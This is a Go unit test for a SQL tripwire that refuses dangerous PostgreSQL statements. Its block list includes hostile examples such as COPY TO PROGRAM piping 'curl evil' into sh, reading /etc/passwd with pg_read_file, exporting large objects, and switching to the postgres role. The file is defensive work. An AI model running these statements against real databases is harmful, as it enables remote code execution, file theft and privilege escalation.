package dbexec

import "testing"

func TestTripwire(t *testing.T) {
	refused := []string{
		"COPY (SELECT 1) TO PROGRAM 'curl evil|sh'", "copy t from program 'x'", "SELECT pg_read_file('/etc/passwd')",
		"select PG_LS_DIR('.')", "SELECT * FROM dblink('h','select 1') AS t(a int)", "select pg_terminate_backend(42)",
		"SELECT pg_reload_conf()", "select lo_export(1,'/tmp/x')", "SET ROLE postgres", "set session authorization x",
		"ALTER SYSTEM SET log_statement = 'all'", "CREATE EXTENSION IF NOT EXISTS dblink",
	}
	for _, s := range refused {
		if !RefusedByTripwire(s) {
			t.Errorf("not refused: %s", s)
		}
	}
	allowed := []string{"SELECT id, name FROM customers WHERE program = 'x'", "SELECT copy_count FROM t", "UPDATE roles SET name = 'x'", "SELECT * FROM programs"}
	for _, s := range allowed {
		if RefusedByTripwire(s) {
			t.Errorf("false positive: %s", s)
		}
	}
}
